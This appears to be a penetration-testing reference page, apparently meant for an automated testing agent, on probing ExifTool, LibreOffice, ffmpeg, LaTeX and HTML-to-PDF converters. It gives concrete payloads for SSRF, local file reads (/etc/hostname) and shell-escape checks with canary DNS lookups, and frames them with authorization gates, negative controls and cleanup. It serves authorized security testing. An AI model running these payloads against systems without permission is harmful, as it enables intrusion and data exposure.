# Document and media processing — ExifTool, LibreOffice, ffmpeg, LaTeX, HTML-to-PDF

§4–§8 plus reporting shape; the converter fingerprint (§1), ImageMagick and Ghostscript are in `skill_ref('web-injection-other', 'document-media-fingerprint-image')`.

## 4. ExifTool (DjVu, CVE-2021-22204)

Fingerprint: server returns/uses image metadata (dimensions, camera, author), or `exiftool` appears in error strings; `-ver` in an error banner; metadata fields in responses equal to exiftool tag names. ExifTool 7.44 and up affected (CISA KEV); fixed in 12.24. Class: crafted DjVu annotation chunk reaches an `eval` in ExifTool's DjVu parser; reachable when the upload can be named/sniffed as DjVu (exiftool detects by content, so a `.jpg` containing a DjVu structure works in many pipelines) and exiftool parses it.

Safe proof: version first (`exiftool -ver` equivalent, or tag `ExifToolVersion` when the app echoes it): version < 12.24 and ≥ 7.44 is the finding. Exercise only with an OOB DNS canary where gated (annotation that performs a single `nslookup`/`curl` to the canary; no file write). Negative control: the same DjVu carrier with an inert annotation; interactions must appear only for the active one. Public tooling (e.g. exiftool-djvu exploit generators) is lab-only for shells; take the canary variant. Completion: version + (when gated) OOB interaction.

## 5. LibreOffice / soffice / unoconv

Fingerprint: DOC/DOCX/ODT/XLSX/PPTX accepted and converted to PDF/PNG; `LibreOffice` Producer. Questions in order:

1. **External content.** ODT/DOCX/XLSX can reference external images, linked files and OLE/`xlink:href` targets. Put an `<draw:image xlink:href="http://CANARY/x.png">` (ODT `content.xml`) or a DOCX `<a:blip r:link>` / `TargetMode="External"` relationship to the canary; interaction shows the converter fetches linked content (SSRF; continue with `skill_ref('web-injection-ssrf', 'detection-vectors')`).
2. **File read via linked content.** `file:///etc/hostname` as a linked image or text-section source (`text:section-source xlink:href`, ODS `WEBSERVICE()`/`HYPERLINK`, linked sheet `='file:///etc/hostname'#$Sheet1.A1`) can render file contents into the converted output; behaviour depends on version and the "update links" setting, so test each shape and log which one rendered. Harmless known file only; link update is often off in headless mode and then returns nothing, which is a negative result, not a failure of the test.
3. **Macros.** Check macro security level (default High/Very High in current releases; headless conversion does not run document macros unless the level was lowered). Test with a document whose macro does nothing but a marker/no-op or OOB DNS only where gated, and only if the engagement permits; a lowered level is a configuration finding on its own.
4. **XXE/zip.** Office files are zips of XML: XXE in the converter's XML parsing → `skill_ref('web-injection-xml', …)`; zip-slip/symlinks in unpackers → `file-upload` reference.

Evidence: canary interactions with UA; the converted output with the known file's text. Cleanup: remove uploaded test documents. Completion: external fetch yes/no, local read yes/no, macros state known.

## 6. ffmpeg

Fingerprint: video/audio upload with thumbnails/transcoding; `Lavf` encoder tag; ffmpeg error strings; OOB UA `Lavf`. Class: HLS playlists (`.m3u8`) make ffmpeg open referenced URLs/protocols. CVE-2016-1897 (concat protocol) and CVE-2016-1898 (subfile protocol) in FFmpeg 2.x allowed local file read exfiltrated in the URL of an HTTP request. Modern ffmpeg restricts protocols for HLS segments by default (`protocol_whitelist`), so run the stages in this order:

1. SSRF stage: `#EXTM3U\n#EXT-X-MEDIA-SEQUENCE:0\n#EXTINF:1.0,\nhttp://CANARY/seg.ts\n#EXT-X-ENDLIST`, uploaded as `.m3u8`/or renamed to an accepted video extension (ffmpeg sniffs content, so mislabelling often works). Interaction = SSRF; continue via `skill_ref('web-injection-ssrf', 'detection-vectors')`.
2. File-read stage (only if stage 1 shows ffmpeg honours playlist URLs and the version is old or protocols are widened): local `file:` segment or `concat:`/`subfile` forms; proof is a harmless file whose first line appears in the outbound URL or in the output frame. Treat a `Protocol not on whitelist` error as the negative result and record it.
3. Gray-box: inspect the invocation for `-protocol_whitelist`, `-allowed_extensions ALL`, and user-controlled input paths.

Completion: remote fetch yes/no; local protocol blocked/allowed with the exact error.

## 7. LaTeX

Fingerprint: "export to PDF" with user text/math, `pdfTeX`/`LaTeX` Producer, `! Undefined control sequence` errors on unbalanced `\`. Shell-escape modes: `-no-shell-escape` (off), restricted (default in TeX Live: a short allow-list of commands such as `bibtex`, `kpsewhich`), `-shell-escape` (full). Steps:

1. **Control**: `\textbf{x}` renders; `\undefinedcommandzz` errors (confirms TeX parses your input).
2. **File read**: `\input{/etc/hostname}` (renders the file as TeX; text with special chars errors, which still leaks via the log) or `\newread\f \openin\f=/etc/hostname \readline\f to\l \l`. Many sandboxes use `openin_any=p` (paranoid: blocks absolute paths and `..`) in `texmf.cnf`; a `tex: not allowed` style refusal is the negative result.
3. **Shell escape state**: `\immediate\write18{…}` is attempted only to prove restricted/full: ordinary check is a harmless allow-listed construct, then OOB DNS (`\immediate\write18{nslookup CANARY}`) where gated. In restricted mode non-allow-listed commands print a notice in the log instead of running; that notice proves the mode. No file-writing, no output-bearing commands.
4. `\usepackage{verbatim}`/`\verbatiminput{/etc/hostname}` avoids special-character failures on file reads.

Evidence: rendered PDF text or log excerpt with the known file's content; canary interaction. Completion: parse yes/no, read allowed/blocked, write18 mode named.

## 8. HTML-to-PDF generators

Fingerprint by PDF `Producer`/`Creator` and by the OOB UA (§1). All three load subresources, which makes them SSRF/file-read engines; chain results through `skill_ref('web-injection-ssrf', 'detection-vectors')` (cloud metadata: `skill_ref('web-injection-ssrf', 'metadata-endpoints')`).

- **wkhtmltopdf** (QtWebKit, old): `<iframe src="file:///etc/hostname">`, `<img src=…>`, `<link rel=attachment href="file:///…">` (older builds embed the file as PDF attachment), JS executes; since 0.12.6 local file access is disabled by default unless `--enable-local-file-access` is passed. Test remote first (canary), then `file:`; a `ProtocolUnknownError`/blocked access message is the negative result. The project is archived upstream, so a present install is itself a finding.
- **Headless Chrome / Puppeteer / Playwright**: JS runs; remote fetch is standard. `file://` works from a `file://` origin or when launched with `--allow-file-access-from-files`/`--disable-web-security`; a page set via `setContent` has an `about:blank` origin and cannot read `file://` via fetch/XHR but `<iframe src=file:///…>` visibility depends on flags, so test each. Read `window.location`/`document.URL` rendering to learn the origin. Also test `--no-sandbox` presence and a debugging port (`--remote-debugging-port` reachable on localhost via SSRF) as separate findings.
- **WeasyPrint**: no JS; fetches `<img>`, `<link rel=stylesheet>`, `@import`, `url()`, and `<link rel=attachment href=…>` embeds the target as a PDF attachment, including `file://` unless a custom `url_fetcher` blocks it; defaults changed since v53, so check the version in the Producer string. Proof: attachment of `/etc/hostname`, extracted with `pdfdetach -list out.pdf`/`pdfdetach -saveall`.

Negative controls: the same HTML with an unresolvable host, and a bare `file:///nonexistent`, to tell fetch-and-embed from template echo. Template injection into the HTML (user text in the document) is the usual entry: reflect-test with `<b>x</b>` first; if reflected, XSS-in-PDF becomes SSRF/file read. Completion: remote fetch, local file access, JS execution each yes/no, with the evidence artefact.

## Reporting shape

Per pipeline: engine + version + how fingerprinted; capability ladder reached (fetch / local read / execution-surface); the exact artefact (canary log line with UA, decoded harmless file); the negative controls; cleanup done; and any RCE class recorded as "version in affected range" when not exercised.
